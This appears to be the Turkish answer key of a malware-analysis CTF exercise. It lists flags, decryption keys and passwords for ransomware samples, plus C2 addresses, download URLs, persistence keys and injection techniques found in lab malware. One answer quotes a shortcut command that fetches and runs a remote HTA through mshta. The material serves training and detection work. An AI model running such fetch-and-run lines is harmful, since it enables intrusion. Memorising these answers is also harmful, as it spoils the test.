# Cevaplar

Önce kendin dene, sonra bak. Hepsinin formatı `stmctf`.

## Şifrelenmiş dosyalar

| Örnek | Flag | Nasıl açıldı? |
|---|---|---|
| `fidye_bash_openssl` | `STMCTF{sh_openssl}` | openssl enc -aes-256-cbc -md sha256. Parola: Nemrut_Dagi_2150 |
| `fidye_cpp` | `STMCTF{cpp_vektor}` | Her bayta uygulanan işlem tersine çevrildi |
| `fidye_csharp` | `STMCTF{cs_rijndael}` | AES-256-CBC. Anahtar: hex d6b552fa0885f5131dd4d3d81e407ad3160c1d2a85df152acc30d9fc82851e17 |
| `fidye_javascript` | `STMCTF{js_aes}` | AES-256-CBC |
| `fidye_karistirma` | `STMCTF{n_karistir}` | Baytların yeri ve değeri eski haline getirildi |
| `fidye_kendi_aes` | `STMCTF{c_aes_cbc}` | AES-128-CBC. Anahtar: hex 4b41513314fdf9af8761462b171df5df  (bellekteki AES anahtar tablosundan) |
| `fidye_komut_satiri` | `STMCTF{fidye_komut_satiri}` | Her bayta uygulanan işlem tersine çevrildi |
| `fidye_powershell` | `STMCTF{ps_aes}` | AES-256-CBC, ilk 16 bayt atlanır |
| `fidye_python_aes_pyc` | `STMCTF{py_aes_cbc}` | AES-128-CBC. Anahtar: Sixteen byte key |
| `fidye_python_fernet` | `STMCTF{py_fernet_anahtar}` | Fernet (AES-128-CBC + HMAC). Anahtar: 6t8LiUcya0s_zE3OR9JOn1djYpkRbJwOLGKTUFBFkpE= |
| `fidye_rastgele_iv` | `STMCTF{rastgele_iv}` | Her bayta uygulanan işlem tersine çevrildi |
| `fidye_saat_tohumu.zip` | `STMCTF{saat_tohum}` | XOR (programın ürettiği anahtar dizisiyle), anahtar saatten üretilmiş. Anahtar dizisinin başı: 8842b47aaaf80e8f7199f40f1c49ea54 |
| `fidye_tarih_tohumu.zip` | `STMCTF{fidye_tarih_tohumu}` | AES-CBC, anahtar şifreleme saatinden üretilmiş. Anahtar: werufvomk |
| `fidye_windows_bcrypt` | `STMCTF{w_bcrypt}` | AES-256-CBC. Anahtar: hex 070c11161b20252a2f34393e43484d52575c61666b70757a7f84898e93989da2 |
| `fidye_windows_cryptoapi` | `STMCTF{w_capi}` | AES-256-CBC. Anahtar: hex 85a9ab8270717f2e750d4906ccdc45356eb425d8afaa19d5103d0ec6725c4ef2 |
| `fidye_windows_rc4` | `STMCTF{w_rc4}` | Aynı işlem ikinci kez uygulanınca açılıyor (XOR gibi) |
| `fidye_xor_linux` | `STMCTF{xor_tekrar}` | Aynı işlem ikinci kez uygulanınca açılıyor (XOR gibi). XOR anahtarı: KediMama! |
| `fidye_xtea` | `STMCTF{c_xtea}` | XTEA. Anahtar: UludagUludagUlud |
| `fidye_zincirleme` | `STMCTF{zincir_xor}` | Zincirleme XOR/toplama: her bayt önceki şifreli bayta bağlı |
| `programsiz_png` | `STMCTF{yalniz_png}` | XOR (anahtar dosya başlığından hesaplandı). XOR anahtarı: s3cr3tK |

## Electron uygulaması

| Örnek | Flag | Nasıl bulundu? |
|---|---|---|
| `electron_asar.zip` | `STMCTF{electron_asar}` | `app.asar` içindeki `main.js` dosyasında duran openssl komutunun şifresini çöz (parola komutta yazıyor) |

## Rapor örnekleri (`rapor_ornekleri.zip`, parolası `infected`)

Bunlarda (biri hariç) flag yok. `zararlilens_sonuc/zararli_raporu.txt` dosyasını okuyarak cevapla.

| Dosya | Soru | Cevap |
|---|---|---|
| `indirici.exe` | Nereden, hangi dosyayı indiriyor? Mutex? | `http://kedi-guncelle.example/dosya/guncelleme.exe`, mutex `Global\KediMutex77` |
| `soket.exe` | C2 adresi ve portu? | `komuta.example:4443` |
| `gizlenen.exe` | Hangi işlemin içine yazıyor? | `notepad.exe` (T1055) |
| `bosaltan.exe` | Hangi işlemin yerine geçiyor? Tekniğin adı? | `svchost.exe`, process hollowing (T1055.012) |
| `kalici.exe` | Kayıt defterinde hangi değeri oluşturuyor? | `HKCU\...\Run\KediGuncelle` |
| `birakan.exe` | İçinden ne çıkıyor? | XOR ile gizlenmiş bir EXE, içinde `STMCTF{dropper_icinden}` |
| `ajan.exe` | C2, port, mutex? | `panel.kapi.example:5577`, `Kapi_Mutex_9f3` |
| `casus.py` | C2 ve indirdiği dosya? | `198.51.100.23:9001`, `liste.pdf` |
| `fatura.bat` | Gizlenmiş PowerShell nereye bağlanıyor? Zamanlanmış görevin adı? | `http://203.0.113.9:8080/adim2.ps1`, `KediGorev` |
| `fatura.vbs` | İndirdiği dosya? | `http://belge.example/fatura.exe` |
| `fatura.doc` | Makro ne indiriyor? | `http://makro.example/yukle.exe` |
| `fatura.pdf` | JavaScript içindeki adres? | `http://pdf.example/ek.docm` |
| `silinmis_makro.doc` | Makronun okunur kodu silinmiş (VBA stomping). Hangi adresten ne indiriyor? | `http://komut.example:8080/adim2.txt` |
| `fatura.lnk` | Kısayol ne çalıştırıyor? | `cmd.exe /c start mshta http://192.0.2.90/a.hta` |
| `elf_ajan` | C2 adresi? Kendini hangi adla gizliyor? | `103.0.113.55:31337`, `[kworker/0:1]` |
